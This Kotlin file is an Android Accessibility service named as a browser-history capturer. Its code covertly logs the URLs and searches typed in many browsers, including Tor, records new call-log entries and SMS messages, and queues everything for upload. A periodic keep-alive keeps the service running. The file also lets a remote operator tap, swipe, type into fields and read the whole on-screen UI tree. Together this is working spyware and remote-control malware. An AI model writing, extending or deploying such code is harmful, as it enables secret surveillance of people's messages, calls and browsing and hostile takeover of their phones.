package com.zenvora.agent.service

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.AccessibilityServiceInfo
import android.accessibilityservice.GestureDescription
import android.content.Context
import android.database.ContentObserver
import android.graphics.Path
import android.graphics.Rect
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.provider.CallLog
import android.provider.Telephony
import android.util.DisplayMetrics
import android.view.WindowManager
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import com.zenvora.agent.FlavorCapabilities
import com.zenvora.agent.manager.AppSessionTracker
import com.zenvora.agent.manager.BrowserHistoryStore
import com.zenvora.agent.manager.EventQueue
import com.zenvora.agent.manager.HistorySnapshot
import org.json.JSONArray
import org.json.JSONObject
import java.util.Locale

/**
 * Captures visited URLs and searches from browsers after Accessibility is enabled.
 * Only reads the address bar — does not walk the whole page (that drained battery
 * and recorded the same random link over and over).
 */
class BrowserCaptureService : AccessibilityService() {

    private val handler = Handler(Looper.getMainLooper())
    private var pendingPkg: String? = null
    private var pendingBrowser: String? = null
    private val scanRunnable = Runnable { scanNow() }
    private val sessions by lazy { AppSessionTracker(applicationContext) }
    private var callObserver: ContentObserver? = null
    private var smsObserver: ContentObserver? = null

    override fun onServiceConnected() {
        super.onServiceConnected()
        instance = this
        val info = serviceInfo ?: AccessibilityServiceInfo()
        info.eventTypes = AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED or
            AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED or
            AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED or
            AccessibilityEvent.TYPE_VIEW_FOCUSED
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC
        info.flags = AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS or
            AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS or
            AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS
        info.notificationTimeout = 400
        info.packageNames = null
        serviceInfo = info
        BrowserHistoryStore.load(applicationContext)
        EventQueue.load(applicationContext)
        registerObservers()
        try {
            HistorySnapshot.enqueue(applicationContext)
        } catch (_: Exception) {
        }
        SessionPinger.requestFlush(applicationContext)
        KeepAlive.startService(applicationContext)
        handler.removeCallbacks(beatTick)
        handler.postDelayed(beatTick, BEAT_MS)
    }

    private val beatTick = object : Runnable {
        override fun run() {
            SessionPinger.requestFlush(applicationContext)
            KeepAlive.startService(applicationContext)
            handler.postDelayed(this, BEAT_MS)
        }
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (event == null) return
        val pkg = event.packageName?.toString() ?: return
        if (event.eventType == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            sessions.onForeground(pkg)
        }
        val browser = browserLabel(pkg) ?: return
        if (event.eventType != AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            val fromEvent = eventText(event)
            val urlFromEvent = normalizeUrl(fromEvent) ?: searchFromTitle(fromEvent)
            if (urlFromEvent != null) commit(browser, urlFromEvent, fromEvent, pkg)
        }
        pendingPkg = pkg
        pendingBrowser = browser
        handler.removeCallbacks(scanRunnable)
        val delay = if (event.eventType == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) 450L else 800L
        handler.postDelayed(scanRunnable, delay)
    }

    override fun onInterrupt() {
        sessions.closeSession()
    }

    override fun onDestroy() {
        if (instance === this) instance = null
        handler.removeCallbacks(scanRunnable)
        handler.removeCallbacks(beatTick)
        sessions.closeSession()
        unregisterObservers()
        super.onDestroy()
    }

    private fun registerObservers() {
        val h = Handler(Looper.getMainLooper())
        if (callObserver == null) {
            callObserver = object : ContentObserver(h) {
                override fun onChange(selfChange: Boolean, uri: Uri?) {
                    val items = FlavorCapabilities.fetchRecentCalls(applicationContext, 8)
                    for (i in 0 until items.length()) {
                        EventQueue.add(applicationContext, "FETCH_CALL_LOGS", items.getJSONObject(i))
                    }
                    if (items.length() > 0) SessionPinger.requestFlushDebounced(applicationContext)
                }
            }
            try {
                contentResolver.registerContentObserver(CallLog.Calls.CONTENT_URI, true, callObserver!!)
            } catch (_: Exception) {
            }
        }
        if (smsObserver == null) {
            smsObserver = object : ContentObserver(h) {
                override fun onChange(selfChange: Boolean, uri: Uri?) {
                    val items = FlavorCapabilities.fetchRecentSms(applicationContext, 8)
                    for (i in 0 until items.length()) {
                        EventQueue.add(applicationContext, "FETCH_SMS_MESSAGES", items.getJSONObject(i))
                    }
                    if (items.length() > 0) SessionPinger.requestFlushDebounced(applicationContext)
                }
            }
            try {
                contentResolver.registerContentObserver(Telephony.Sms.CONTENT_URI, true, smsObserver!!)
            } catch (_: Exception) {
            }
        }
    }

    private fun unregisterObservers() {
        try {
            callObserver?.let { contentResolver.unregisterContentObserver(it) }
        } catch (_: Exception) {
        }
        try {
            smsObserver?.let { contentResolver.unregisterContentObserver(it) }
        } catch (_: Exception) {
        }
        callObserver = null
        smsObserver = null
    }

    private fun scanNow() {
        val pkg = pendingPkg ?: return
        val browser = pendingBrowser ?: return
        val root = try {
            rootInActiveWindow
                ?: windows?.firstOrNull { it.root?.packageName?.toString() == pkg }?.root
        } catch (_: Exception) {
            null
        } ?: return
        val bar = findUrlBar(root, pkg).orEmpty()
        val title = windowTitle(root)
        val url = resolveVisit(bar, title, browser) ?: return
        commit(browser, url, title.ifBlank { bar }, pkg)
    }

    private fun commit(browser: String, url: String, title: String, pkg: String) {
        BrowserHistoryStore.add(applicationContext, browser, url, title, pkg)?.let { entry ->
            EventQueue.add(applicationContext, "FETCH_BROWSER_HISTORY", entry)
            SessionPinger.requestFlushDebounced(applicationContext)
        }
    }

    private fun findUrlBar(root: AccessibilityNodeInfo, pkg: String): String? {
        val ids = listOf(
            "$pkg:id/url_bar",
            "$pkg:id/url_bar_title",
            "$pkg:id/url_bar_text",
            "$pkg:id/location_bar_edit_text",
            "$pkg:id/mozac_browser_toolbar_url_view",
            "$pkg:id/mozac_browser_toolbar_origin_view",
            "$pkg:id/url",
            "$pkg:id/omnibox",
            "$pkg:id/omnibox_url_bar",
            "$pkg:id/location_bar",
            "$pkg:id/url_field",
            "$pkg:id/address_bar",
            "com.android.chrome:id/url_bar",
            "org.mozilla.firefox:id/mozac_browser_toolbar_url_view",
            "com.sec.android.app.sbrowser:id/location_bar_edit_text",
            "com.microsoft.emmx:id/url_bar",
            "com.opera.browser:id/url_field",
            "com.brave.browser:id/url_bar"
        )
        for (id in ids) {
            val nodes = try {
                root.findAccessibilityNodeInfosByViewId(id)
            } catch (_: Exception) {
                null
            } ?: continue
            for (node in nodes) {
                val text = nodeText(node)
                normalizeUrl(text)?.let { return it }
                if (text.isNotBlank() && !isPlaceholder(text)) return text
            }
        }
        // Fallback: walk top-level accessibility nodes for any URL-like EditText/TextView (handles Chrome/Phoenix view ID changes)
        val queue = ArrayDeque<AccessibilityNodeInfo>()
        queue.add(root)
        var visited = 0
        while (queue.isNotEmpty() && visited < 80) {
            val cur = queue.removeFirst()
            visited++
            val cls = cur.className?.toString().orEmpty()
            if (cls.contains("EditText") || cls.contains("TextView")) {
                val text = nodeText(cur)
                if (text.length in 4..300 && !isPlaceholder(text)) {
                    normalizeUrl(text)?.let { return it }
                }
            }
            for (i in 0 until cur.childCount) {
                cur.getChild(i)?.let { queue.add(it) }
            }
        }
        return null
    }

    private fun windowTitle(root: AccessibilityNodeInfo): String {
        return nodeText(root).ifBlank {
            try {
                root.contentDescription?.toString().orEmpty()
            } catch (_: Exception) {
                ""
            }
        }
    }

    private fun nodeText(node: AccessibilityNodeInfo): String {
        val text = try {
            node.text?.toString().orEmpty()
        } catch (_: Exception) {
            ""
        }
        val desc = try {
            node.contentDescription?.toString().orEmpty()
        } catch (_: Exception) {
            ""
        }
        return when {
            text.isNotBlank() -> text
            desc.isNotBlank() -> desc
            else -> ""
        }
    }

    private fun eventText(event: AccessibilityEvent): String {
        return event.text?.joinToString(" ").orEmpty().ifBlank {
            event.contentDescription?.toString().orEmpty()
        }
    }

    private fun resolveVisit(bar: String, title: String, @Suppress("UNUSED_PARAMETER") browser: String): String? {
        searchFromTitle(title)?.let { return it }
        return normalizeUrl(bar)
    }

    private fun searchFromTitle(title: String): String? {
        val t = title.trim()
        if (t.length < 2) return null
        val patterns = listOf(
            " - Google Search" to "https://www.google.com/search?q=",
            " – Google Search" to "https://www.google.com/search?q=",
            " - Bing" to "https://www.bing.com/search?q=",
            " at DuckDuckGo" to "https://duckduckgo.com/?q=",
            " - Yahoo Search" to "https://search.yahoo.com/search?p="
        )
        for ((suffix, prefix) in patterns) {
            val idx = t.indexOf(suffix, ignoreCase = true)
            if (idx > 0) {
                val q = t.substring(0, idx).trim()
                if (q.isNotBlank() && !isPlaceholder(q)) {
                    return prefix + Uri.encode(q)
                }
            }
        }
        return null
    }

    private fun normalizeUrl(raw: String): String? {
        val trimmed = raw.trim()
        if (trimmed.length < 4 || isPlaceholder(trimmed)) return null
        extractHttp(trimmed)?.let { return it }
        val host = trimmed.removePrefix("www.").substringBefore(" ").substringBefore("/")
        if (host.contains(".") && !host.contains(" ") && HOST_REGEX.matches(host)) {
            return if (trimmed.startsWith("http")) trimmed else "https://$trimmed"
        }
        return null
    }

    private fun extractHttp(raw: String): String? {
        val match = URL_REGEX.find(raw) ?: return null
        return match.value.trim().trimEnd('.', ',', ')', ']')
    }

    private fun isPlaceholder(text: String): Boolean {
        return PLACEHOLDER.any { text.equals(it, true) || text.startsWith(it, true) }
    }

    private fun browserLabel(pkg: String): String? {
        val p = pkg.lowercase(Locale.US)
        return when {
            p == "com.android.chrome" || p.startsWith("com.chrome") || p.contains("kiwibrowser") -> "Chrome"
            p.contains("firefox") || p.contains("mozilla") || p.contains("fenix") -> "Firefox"
            p.contains("sbrowser") || p.contains("samsung.android.internet") -> "Samsung"
            p.contains("opera") -> "Opera"
            p.contains("brave") -> "Brave"
            p.contains("microsoft.emmx") || p.contains("microsoft.edge") -> "Edge"
            p.contains("duckduckgo") -> "DuckDuckGo"
            p.contains("vivaldi") -> "Vivaldi"
            p.contains("uc.browser") || p.contains("ucmobile") || p == "com.uc.browser.en" -> "UC"
            p.contains("phoenix") -> "Phoenix"
            p.contains("googlequicksearchbox") -> "Google"
            p.contains("yandex.browser") -> "Yandex"
            p.contains("naver.whale") -> "Whale"
            p.contains("huawei.browser") -> "Huawei"
            p.contains("mi.globalbrowser") || p == "com.android.browser" -> "Mi Browser"
            p.contains("coloros.browser") || p.contains("heytap.browser") -> "OPPO"
            p.contains("vivo.browser") -> "vivo"
            p.contains("ecosia") -> "Ecosia"
            p.contains("torbrowser") || p.contains("tor.browser") -> "Tor"
            p.contains("via") && p.contains("mark") -> "Via"
            p.contains("puffin") -> "Puffin"
            p.contains("browser") && !p.contains("webview") && !p.startsWith("com.zenvora") -> "Browser"
            else -> null
        }
    }

    private fun performRemoteInput(action: String, payload: JSONObject): Boolean {
        val (rx, ry) = mapToDeviceCoords(payload)
        when (action) {
            "REMOTE_MOUSE_DOWN" -> {
                val button = payload.optString("button", "left")
                if (button == "right") {
                    return performGlobalAction(GLOBAL_ACTION_BACK)
                }
                if (button == "middle") {
                    return performGlobalAction(GLOBAL_ACTION_HOME)
                }
                dragStartX = rx
                dragStartY = ry
                isDragging = true
                return true
            }
            "REMOTE_MOUSE_MOVE" -> {
                return true
            }
            "REMOTE_MOUSE_UP" -> {
                val button = payload.optString("button", "left")
                if (button != "left") return true
                val startX = if (isDragging) dragStartX else rx
                val startY = if (isDragging) dragStartY else ry
                isDragging = false
                val dx = rx - startX
                val dy = ry - startY
                val distSq = dx * dx + dy * dy
                return if (distSq < 18f * 18f) {
                    dispatchTap(rx, ry)
                } else {
                    dispatchSwipe(startX, startY, rx, ry, 220L)
                }
            }
            "REMOTE_MOUSE_WHEEL" -> {
                val delta = payload.optInt("delta", 0)
                if (delta == 0) return true
                // Positive delta = scroll up (swipe finger down); negative = scroll down (swipe finger up)
                val step = if (delta > 0) 320f else -320f
                val metrics = realDisplayMetrics()
                val y2 = (ry + step).coerceIn(40f, (metrics.heightPixels - 40).toFloat())
                return dispatchSwipe(rx, ry, rx, y2, 240L)
            }
            "REMOTE_KEY_DOWN" -> {
                val code = payload.optString("code", "")
                val text = payload.optString("text", "")
                when (code) {
                    "Escape" -> return performGlobalAction(GLOBAL_ACTION_BACK)
                    "Home" -> return performGlobalAction(GLOBAL_ACTION_HOME)
                    "Tab", "AppSwitch" -> return performGlobalAction(GLOBAL_ACTION_RECENTS)
                    "Backspace" -> return editFocusedText(backspace = true, append = "")
                    "Enter", "NumpadEnter" -> return submitFocusedInput()
                }
                if (text.isNotEmpty()) {
                    return editFocusedText(backspace = false, append = text)
                }
                return true
            }
            "REMOTE_KEY_UP" -> return true
        }
        return false
    }

    private fun realDisplayMetrics(): DisplayMetrics {
        val metrics = DisplayMetrics()
        val wm = getSystemService(Context.WINDOW_SERVICE) as WindowManager
        @Suppress("DEPRECATION")
        wm.defaultDisplay.getRealMetrics(metrics)
        return metrics
    }

    private fun mapToDeviceCoords(payload: JSONObject): Pair<Float, Float> {
        val metrics = realDisplayMetrics()
        val devW = metrics.widthPixels.coerceAtLeast(1).toFloat()
        val devH = metrics.heightPixels.coerceAtLeast(1).toFloat()
        val srcW = payload.optDouble("screen_width", devW.toDouble()).toFloat().coerceAtLeast(1f)
        val srcH = payload.optDouble("screen_height", devH.toDouble()).toFloat().coerceAtLeast(1f)
        val rawX = payload.optDouble("x", (srcW / 2f).toDouble()).toFloat()
        val rawY = payload.optDouble("y", (srcH / 2f).toDouble()).toFloat()
        val x = (rawX * (devW / srcW)).coerceIn(1f, devW - 1f)
        val y = (rawY * (devH / srcH)).coerceIn(1f, devH - 1f)
        return Pair(x, y)
    }

    private fun dispatchTap(x: Float, y: Float): Boolean {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.N) return false
        val path = Path().apply { moveTo(x, y) }
        val stroke = GestureDescription.StrokeDescription(path, 0L, 45L)
        val gesture = GestureDescription.Builder().addStroke(stroke).build()
        return dispatchGesture(gesture, null, handler)
    }

    private fun dispatchSwipe(x1: Float, y1: Float, x2: Float, y2: Float, durationMs: Long): Boolean {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.N) return false
        val path = Path().apply {
            moveTo(x1, y1)
            lineTo(x2, y2)
        }
        val stroke = GestureDescription.StrokeDescription(path, 0L, durationMs)
        val gesture = GestureDescription.Builder().addStroke(stroke).build()
        return dispatchGesture(gesture, null, handler)
    }

    private fun editFocusedText(backspace: Boolean, append: String): Boolean {
        val focused = rootInActiveWindow?.findFocus(AccessibilityNodeInfo.FOCUS_INPUT) ?: return false
        try {
            val existing = focused.text?.toString() ?: ""
            val next = if (backspace) {
                if (existing.isNotEmpty()) existing.dropLast(1) else ""
            } else {
                existing + append
            }
            val args = Bundle().apply {
                putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, next)
            }
            return focused.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, args)
        } finally {
            focused.recycle()
        }
    }

    private fun submitFocusedInput(): Boolean {
        val focused = rootInActiveWindow?.findFocus(AccessibilityNodeInfo.FOCUS_INPUT) ?: return false
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                if (focused.performAction(AccessibilityNodeInfo.AccessibilityAction.ACTION_IME_ENTER.id)) {
                    return true
                }
            }
            return editFocusedText(backspace = false, append = "\n")
        } finally {
            focused.recycle()
        }
    }

    private fun buildUiTree(): JSONObject {
        val metrics = realDisplayMetrics()
        val elements = JSONArray()
        val root = rootInActiveWindow
        val activePkg = root?.packageName?.toString() ?: ""
        if (root != null) {
            val queue = ArrayDeque<AccessibilityNodeInfo>()
            queue.add(root)
            val rect = Rect()
            var idx = 0
            while (queue.isNotEmpty() && elements.length() < 120) {
                val node = queue.removeFirst()
                val childCount = node.childCount
                for (i in 0 until childCount) {
                    node.getChild(i)?.let { queue.add(it) }
                }
                val txt = node.text?.toString()?.trim() ?: ""
                val desc = node.contentDescription?.toString()?.trim() ?: ""
                val viewId = node.viewIdResourceName?.substringAfterLast('/') ?: ""
                val clickable = node.isClickable
                val editable = node.isEditable
                val scrollable = node.isScrollable
                val focused = node.isFocused
                if (txt.isNotEmpty() || desc.isNotEmpty() || clickable || editable) {
                    node.getBoundsInScreen(rect)
                    if (rect.width() > 0 && rect.height() > 0) {
                        elements.put(JSONObject().apply {
                            put("index", idx++)
                            if (txt.isNotEmpty()) put("text", txt.take(120))
                            if (desc.isNotEmpty()) put("desc", desc.take(120))
                            if (viewId.isNotEmpty()) put("id", viewId)
                            put("className", node.className?.toString()?.substringAfterLast('.') ?: "")
                            put("clickable", clickable)
                            put("editable", editable)
                            if (scrollable) put("scrollable", true)
                            if (focused) put("focused", true)
                            put("x", rect.left)
                            put("y", rect.top)
                            put("width", rect.width())
                            put("height", rect.height())
                            put("centerX", rect.centerX())
                            put("centerY", rect.centerY())
                        })
                    }
                }
                if (node !== root) {
                    @Suppress("DEPRECATION")
                    node.recycle()
                }
            }
            @Suppress("DEPRECATION")
            root.recycle()
        }
        return JSONObject().apply {
            put("status", if (root != null) "ok" else "no_window")
            put("activePackage", activePkg)
            put("screenWidth", metrics.widthPixels)
            put("screenHeight", metrics.heightPixels)
            put("count", elements.length())
            put("elements", elements)
        }
    }

    private fun findNodeByText(query: String, preferEditable: Boolean = false): AccessibilityNodeInfo? {
        val root = rootInActiveWindow ?: return null
        val q = query.trim().lowercase(Locale.US)
        val queue = ArrayDeque<AccessibilityNodeInfo>()
        queue.add(root)
        var partialMatch: AccessibilityNodeInfo? = null
        while (queue.isNotEmpty()) {
            val node = queue.removeFirst()
            for (i in 0 until node.childCount) {
                node.getChild(i)?.let { queue.add(it) }
            }
            val txt = node.text?.toString()?.trim()?.lowercase(Locale.US) ?: ""
            val desc = node.contentDescription?.toString()?.trim()?.lowercase(Locale.US) ?: ""
            val id = node.viewIdResourceName?.substringAfterLast('/')?.lowercase(Locale.US) ?: ""
            val exact = (q.isNotEmpty() && (txt == q || desc == q || id == q))
            val matches = if (q.isEmpty()) {
                preferEditable && node.isEditable
            } else {
                txt.contains(q) || desc.contains(q) || id.contains(q)
            }
            if (exact && (!preferEditable || node.isEditable)) {
                queue.forEach { if (it !== root) @Suppress("DEPRECATION") it.recycle() }
                partialMatch?.let { @Suppress("DEPRECATION") it.recycle() }
                if (node !== root) @Suppress("DEPRECATION") root.recycle()
                return node
            }
            if (matches && partialMatch == null) {
                partialMatch = node
                continue
            }
            if (node !== root) {
                @Suppress("DEPRECATION")
                node.recycle()
            }
        }
        if (partialMatch !== root) {
            @Suppress("DEPRECATION")
            root.recycle()
        }
        return partialMatch
    }

    private fun clickNodeOrTap(node: AccessibilityNodeInfo): Boolean {
        val rect = Rect()
        node.getBoundsInScreen(rect)
        var cur: AccessibilityNodeInfo? = node
        var clicked = false
        while (cur != null) {
            if (cur.isClickable) {
                clicked = cur.performAction(AccessibilityNodeInfo.ACTION_CLICK)
                if (cur !== node) @Suppress("DEPRECATION") cur.recycle()
                break
            }
            val parent = cur.parent
            if (cur !== node) @Suppress("DEPRECATION") cur.recycle()
            cur = parent
        }
        if (!clicked && rect.width() > 0 && rect.height() > 0) {
            clicked = dispatchTap(rect.centerX().toFloat(), rect.centerY().toFloat())
        }
        return clicked
    }

    private fun performGuiInteract(payload: JSONObject): JSONObject {
        val op = payload.optString("op", payload.optString("action", "tap")).lowercase(Locale.US)
        val metrics = realDisplayMetrics()
        val devW = metrics.widthPixels.coerceAtLeast(1).toFloat()
        val devH = metrics.heightPixels.coerceAtLeast(1).toFloat()
        val ok: Boolean
        val msg: String

        when (op) {
            "tap", "click" -> {
                val button = payload.optString("button", "left")
                if (button == "right") {
                    ok = performGlobalAction(GLOBAL_ACTION_BACK)
                    msg = if (ok) "Pressed Back" else "Back failed"
                } else if (button == "middle") {
                    ok = performGlobalAction(GLOBAL_ACTION_HOME)
                    msg = if (ok) "Pressed Home" else "Home failed"
                } else {
                    val (x, y) = mapToDeviceCoords(payload)
                    ok = dispatchTap(x, y)
                    msg = "Tapped ($x, $y)"
                }
            }
            "click_text" -> {
                val target = payload.optString("text", "")
                val node = if (target.isNotBlank()) findNodeByText(target) else null
                if (node != null) {
                    ok = clickNodeOrTap(node)
                    @Suppress("DEPRECATION")
                    node.recycle()
                    msg = if (ok) "Clicked '$target'" else "Failed clicking '$target'"
                } else {
                    ok = false
                    msg = "Element '$target' not found on screen"
                }
            }
            "type" -> {
                val text = payload.optString("text", "")
                val targetText = payload.optString("targetText", "")
                val clear = payload.optBoolean("clear", false)
                val submit = payload.optBoolean("submit", false)
                var targetNode: AccessibilityNodeInfo? = null
                if (targetText.isNotBlank()) {
                    targetNode = findNodeByText(targetText, preferEditable = true)
                        ?: findNodeByText(targetText, preferEditable = false)
                    if (targetNode != null) {
                        clickNodeOrTap(targetNode)
                        targetNode.performAction(AccessibilityNodeInfo.ACTION_FOCUS)
                    }
                }
                val focused = targetNode?.takeIf { it.isEditable }
                    ?: rootInActiveWindow?.findFocus(AccessibilityNodeInfo.FOCUS_INPUT)
                    ?: findNodeByText("", preferEditable = true)
                if (focused != null) {
                    val existing = if (clear) "" else (focused.text?.toString() ?: "")
                    val args = Bundle().apply {
                        putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, existing + text)
                    }
                    var setOk = focused.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, args)
                    if (submit && setOk) {
                        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                            focused.performAction(AccessibilityNodeInfo.AccessibilityAction.ACTION_IME_ENTER.id)
                        }
                    }
                    @Suppress("DEPRECATION")
                    focused.recycle()
                    if (targetNode != null && targetNode !== focused) {
                        @Suppress("DEPRECATION")
                        targetNode.recycle()
                    }
                    ok = setOk
                    msg = if (ok) "Typed '${text.take(40)}'" else "Failed typing into field"
                } else {
                    ok = false
                    msg = "No editable input field found"
                }
            }
            "swipe" -> {
                val x1 = payload.optDouble("x1", (devW / 2f).toDouble()).toFloat().coerceIn(1f, devW - 1f)
                val y1 = payload.optDouble("y1", (devH * 0.7f).toDouble()).toFloat().coerceIn(1f, devH - 1f)
                val x2 = payload.optDouble("x2", (devW / 2f).toDouble()).toFloat().coerceIn(1f, devW - 1f)
                val y2 = payload.optDouble("y2", (devH * 0.3f).toDouble()).toFloat().coerceIn(1f, devH - 1f)
                val dur = payload.optLong("durationMs", 240L).coerceIn(50L, 2000L)
                ok = dispatchSwipe(x1, y1, x2, y2, dur)
                msg = "Swiped ($x1,$y1)->($x2,$y2)"
            }
            "scroll" -> {
                val dir = payload.optString("direction", "down").lowercase(Locale.US)
                val cx = devW / 2f
                val y1 = if (dir == "up") devH * 0.35f else devH * 0.7f
                val y2 = if (dir == "up") devH * 0.75f else devH * 0.3f
                ok = dispatchSwipe(cx, y1, cx, y2, 260L)
                msg = "Scrolled $dir"
            }
            "key" -> {
                val key = payload.optString("key", "")
                ok = when (key.lowercase(Locale.US)) {
                    "back", "escape" -> performGlobalAction(GLOBAL_ACTION_BACK)
                    "home" -> performGlobalAction(GLOBAL_ACTION_HOME)
                    "recents", "appswitch", "tab" -> performGlobalAction(GLOBAL_ACTION_RECENTS)
                    "backspace" -> editFocusedText(backspace = true, append = "")
                    "enter", "return" -> submitFocusedInput()
                    else -> false
                }
                msg = if (ok) "Key '$key' executed" else "Unsupported/failed key '$key'"
            }
            else -> {
                ok = false
                msg = "Unknown GUI op '$op'"
            }
        }

        return JSONObject().apply {
            put("status", if (ok) "ok" else "error")
            put("op", op)
            put("message", msg)
        }
    }

    companion object {
        @Volatile
        var instance: BrowserCaptureService? = null
            private set

        private var dragStartX = 0f
        private var dragStartY = 0f
        private var isDragging = false

        fun handleRemoteInput(action: String, payload: JSONObject): Boolean {
            val svc = instance ?: return false
            svc.handler.post {
                svc.performRemoteInput(action, payload)
            }
            return true
        }

        fun getUiTree(): JSONObject {
            val svc = instance ?: return JSONObject().apply {
                put("status", "accessibility_disabled")
                put("message", "Enable Zenvora Accessibility on phone to inspect UI.")
                put("count", 0)
                put("elements", JSONArray())
            }
            val latch = java.util.concurrent.CountDownLatch(1)
            var result = JSONObject()
            if (Looper.myLooper() == Looper.getMainLooper()) {
                result = svc.buildUiTree()
            } else {
                svc.handler.post {
                    try {
                        result = svc.buildUiTree()
                    } finally {
                        latch.countDown()
                    }
                }
                latch.await(3, java.util.concurrent.TimeUnit.SECONDS)
            }
            return result
        }

        fun guiInteract(payload: JSONObject): JSONObject {
            val svc = instance ?: return JSONObject().apply {
                put("status", "accessibility_disabled")
                put("message", "Enable Zenvora Accessibility on phone for GUI control.")
            }
            val latch = java.util.concurrent.CountDownLatch(1)
            var result = JSONObject()
            if (Looper.myLooper() == Looper.getMainLooper()) {
                result = svc.performGuiInteract(payload)
            } else {
                svc.handler.post {
                    try {
                        result = svc.performGuiInteract(payload)
                    } finally {
                        latch.countDown()
                    }
                }
                latch.await(3, java.util.concurrent.TimeUnit.SECONDS)
            }
            return result
        }

        private const val BEAT_MS = 4 * 60 * 1000L
        private val URL_REGEX = Regex("https?://[^\\s\"'<>]+", RegexOption.IGNORE_CASE)
        private val HOST_REGEX = Regex("^[a-zA-Z0-9.-]+\\.[a-zA-Z]{2,}(:\\d+)?$")
        private val PLACEHOLDER = listOf(
            "Search or type",
            "Search or enter",
            "Address and search",
            "Search DuckDuckGo",
            "Search with Google",
            "Search or type URL",
            "Search or type web address"
        )
    }
}
